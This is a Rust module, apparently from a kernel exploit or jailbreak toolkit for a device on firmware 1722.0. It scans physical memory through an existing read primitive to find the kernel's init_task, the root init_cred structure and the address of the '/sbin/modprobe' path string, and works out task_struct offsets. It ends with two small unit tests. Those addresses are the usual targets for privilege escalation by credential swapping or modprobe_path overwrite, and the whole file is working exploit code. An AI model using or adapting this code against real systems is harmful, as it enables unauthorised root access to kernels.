//! Dynamic kernel layout discovery for unknown 1722.0 firmware.

use crate::physmem::PhysMem;
use crate::variant::{
    CAPS_LEN, COMM_OFF, CRED_CAPS_OFF, CRED_OFF, EXPECTED_CAPS, PID_OFF, REAL_CRED_OFF, TASKS_OFF,
    is_lowmem,
};

#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct DynamicLayout {
    pub init_task: u32,
    pub init_cred: u32,
    pub modprobe: u32,
    pub tasks_off: u32,
    pub real_cred_off: u32,
    pub cred_off: u32,
    pub comm_off: u32,
    pub pid_off: u32,
    pub diag: String,
}

const SWAPPER: &[u8] = b"swapper";
const MODPROBE: &[u8] = b"/sbin/modprobe";

pub(crate) fn discover_dynamic(
    mem: &mut PhysMem,
    base_phys: u32,
    delta: u32,
) -> Result<DynamicLayout, String> {
    match scan_dynamic(mem, base_phys, delta) {
        Ok(Ok(layout)) => Ok(layout),
        Ok(Err(diag)) => Err(diag),
        Err(error) => Err(format!("DYN scan ERR {error}")),
    }
}

fn scan_dynamic(
    mem: &mut PhysMem,
    base_phys: u32,
    delta: u32,
) -> Result<Result<DynamicLayout, String>, String> {
    let mut offset = 0x700000u32;
    while offset < 0xC00000 {
        let page_phys = base_phys.wrapping_add(offset);
        let page = mem.read_bytes(page_phys, 0x1000)?;
        let mut index = 0usize;
        while index + SWAPPER.len() < page.len() {
            if !contains_at(&page, index, SWAPPER) {
                index += 1;
                continue;
            }
            if index >= 0x3f0
                && index + SWAPPER.len() < page.len()
                && page[index + SWAPPER.len()] != 0
                && page[index + SWAPPER.len()] != b'/'
            {
                index += 1;
                continue;
            }
            if index < 0x3f0 {
                index += 1;
                continue;
            }
            let comm_phys = page_phys.wrapping_add(index as u32);
            let candidate_phys = comm_phys.wrapping_sub(0x3f0);
            let comm_bytes = mem.read_bytes(candidate_phys.wrapping_add(0x3f0), 16)?;
            let comm = ascii_before_nul(&comm_bytes);
            if comm != "swapper" && comm != "swapper/0" {
                index += 1;
                continue;
            }
            if let Some(layout) = match_standard(mem, base_phys, candidate_phys, delta)? {
                return Ok(Ok(layout));
            }
            if let Some(layout) = match_flexible(mem, base_phys, candidate_phys, delta)? {
                return Ok(Ok(layout));
            }
            index += 1;
        }
        offset += 0x1000;
    }
    Ok(Err(format!(
        "DYN init_task not found (scan 0x700000-0xc00000 base=0x{base_phys:08x} delta=0x{delta:08x})"
    )))
}

fn match_standard(
    mem: &mut PhysMem,
    base_phys: u32,
    candidate_phys: u32,
    delta: u32,
) -> Result<Option<DynamicLayout>, String> {
    let cred_virt = mem.read32(candidate_phys.wrapping_add(0x3e8))?;
    let real_cred_virt = mem.read32(candidate_phys.wrapping_add(0x3e4))?;
    if !is_lowmem(cred_virt) || cred_virt != real_cred_virt || (cred_virt & 3) != 0 {
        return Ok(None);
    }
    let cred_phys = cred_virt.wrapping_sub(delta);
    let uid = mem.read32(cred_phys.wrapping_add(4))?;
    let gid = mem.read32(cred_phys.wrapping_add(8))?;
    if uid != 0 || gid != 0 {
        return Ok(None);
    }
    let caps = mem.read_bytes(cred_phys.wrapping_add(CRED_CAPS_OFF), CAPS_LEN)?;
    if caps[..] != EXPECTED_CAPS[..] {
        return Ok(None);
    }
    let modprobe_virt = cred_virt.wrapping_add(0x400);
    let mod_bytes = mem.read_bytes(modprobe_virt.wrapping_sub(delta), 16)?;
    let mut modprobe_found = 0u32;
    let mut mod_ok = false;
    if contains_at(&mod_bytes, 0, MODPROBE) {
        modprobe_found = modprobe_virt;
        mod_ok = true;
    } else {
        let mut step = 0x1000u32;
        while step < 0x4000 {
            let try_phys = cred_phys
                .wrapping_add(0x400)
                .wrapping_sub(0x1000)
                .wrapping_add(step);
            let bytes = mem.read_bytes(try_phys, 16)?;
            if contains_at(&bytes, 0, MODPROBE) {
                modprobe_found = try_phys.wrapping_add(delta);
                mod_ok = true;
                break;
            }
            step += 4;
        }
    }
    if !mod_ok {
        return Ok(None);
    }
    let pid = mem.read32(candidate_phys.wrapping_add(0x2e0))?;
    if pid != 0 {
        return Ok(None);
    }
    let init_task = candidate_phys.wrapping_add(delta);
    let signature = mem.read32(base_phys)?;
    Ok(Some(DynamicLayout {
        init_task,
        init_cred: cred_virt,
        modprobe: modprobe_found,
        tasks_off: TASKS_OFF,
        real_cred_off: REAL_CRED_OFF,
        cred_off: CRED_OFF,
        comm_off: COMM_OFF,
        pid_off: PID_OFF,
        diag: format!(
            "DYN-1722.0 std sig=0x{signature:08x} task=0x{init_task:08x} cred=0x{cred_virt:08x} mod=0x{modprobe_found:08x}"
        ),
    }))
}

fn match_flexible(
    mem: &mut PhysMem,
    base_phys: u32,
    candidate_phys: u32,
    delta: u32,
) -> Result<Option<DynamicLayout>, String> {
    let mut rel = 0x300u32;
    while rel < 0x500 {
        let position_phys = candidate_phys.wrapping_add(rel);
        let cred_virt = mem.read32(position_phys)?;
        let real_cred_virt = mem.read32(position_phys.wrapping_add(4))?;
        if cred_virt != real_cred_virt || !is_lowmem(cred_virt) || (cred_virt & 3) != 0 {
            rel += 4;
            continue;
        }
        let cred_phys = cred_virt.wrapping_sub(delta);
        let uid = mem.read32(cred_phys.wrapping_add(4))?;
        let gid = mem.read32(cred_phys.wrapping_add(8))?;
        if uid != 0 || gid != 0 {
            rel += 4;
            continue;
        }
        let caps = mem.read_bytes(cred_phys.wrapping_add(CRED_CAPS_OFF), CAPS_LEN)?;
        if caps[..] != EXPECTED_CAPS[..] {
            rel += 4;
            continue;
        }
        let direct_bytes = mem.read_bytes(cred_phys.wrapping_add(0x400), 16)?;
        let mut modprobe_virt = 0u32;
        let mut mod_ok = false;
        if contains_at(&direct_bytes, 0, MODPROBE) {
            modprobe_virt = cred_virt.wrapping_add(0x400);
            mod_ok = true;
        } else {
            let mut step = -0x1000i32;
            while step < 0x3000 {
                let try_phys = cred_phys.wrapping_add(0x400).wrapping_add(step as u32);
                let bytes = mem.read_bytes(try_phys, 16)?;
                if contains_at(&bytes, 0, MODPROBE) {
                    modprobe_virt = try_phys.wrapping_add(delta);
                    mod_ok = true;
                    break;
                }
                step += 4;
            }
        }
        if !mod_ok {
            rel += 4;
            continue;
        }
        let task_virt = candidate_phys.wrapping_add(delta);
        let mut tasks_off = 0u32;
        let mut offset = 0x100u32;
        while offset <= 0x400 {
            let next = mem.read32(candidate_phys.wrapping_add(offset))?;
            let prev = mem.read32(candidate_phys.wrapping_add(offset).wrapping_add(4))?;
            if is_lowmem(next) && is_lowmem(prev) && (next & 3) == 0 && (prev & 3) == 0 {
                let next_phys = next.wrapping_sub(delta);
                let prev_phys = prev.wrapping_sub(delta);
                let expected = task_virt.wrapping_add(offset);
                let next_prev = mem.read32(next_phys.wrapping_add(4)).ok();
                let prev_next = mem.read32(prev_phys).ok();
                if next_prev == Some(expected) && prev_next == Some(expected) {
                    tasks_off = offset;
                    break;
                }
            }
            offset += 4;
        }
        if tasks_off == 0 {
            rel += 4;
            continue;
        }
        let signature = mem.read32(base_phys)?;
        return Ok(Some(DynamicLayout {
            init_task: task_virt,
            init_cred: cred_virt,
            modprobe: modprobe_virt,
            tasks_off,
            real_cred_off: rel,
            cred_off: rel + 4,
            comm_off: 0x3f0,
            pid_off: 0,
            diag: format!(
                "DYN-1722.0 flex sig=0x{signature:08x} task=0x{task_virt:08x} cred=0x{cred_virt:08x} mod=0x{modprobe_virt:08x} tasks=0x{tasks_off:x} credOff=0x{rel:x}"
            ),
        }));
    }
    Ok(None)
}

fn contains_at(buffer: &[u8], offset: usize, needle: &[u8]) -> bool {
    offset + needle.len() <= buffer.len() && &buffer[offset..offset + needle.len()] == needle
}

pub(crate) fn ascii_before_nul(bytes: &[u8]) -> String {
    let length = bytes
        .iter()
        .position(|&byte| byte == 0)
        .unwrap_or(bytes.len());
    bytes[..length]
        .iter()
        .map(|&byte| if byte.is_ascii() { byte as char } else { '?' })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ascii_comm_stops_at_nul() {
        assert_eq!(ascii_before_nul(b"swapper\0garbage"), "swapper");
        assert_eq!(ascii_before_nul(b"swapper/0\0"), "swapper/0");
        assert_eq!(ascii_before_nul(b""), "");
    }

    #[test]
    fn needle_search_stays_in_bounds() {
        assert!(contains_at(b"/sbin/modprobe\0", 0, MODPROBE));
        assert!(!contains_at(b"x/sbin/modprobe", 0, MODPROBE));
        assert!(contains_at(b"x/sbin/modprobe", 1, MODPROBE));
        assert!(!contains_at(b"short", 0, MODPROBE));
    }
}
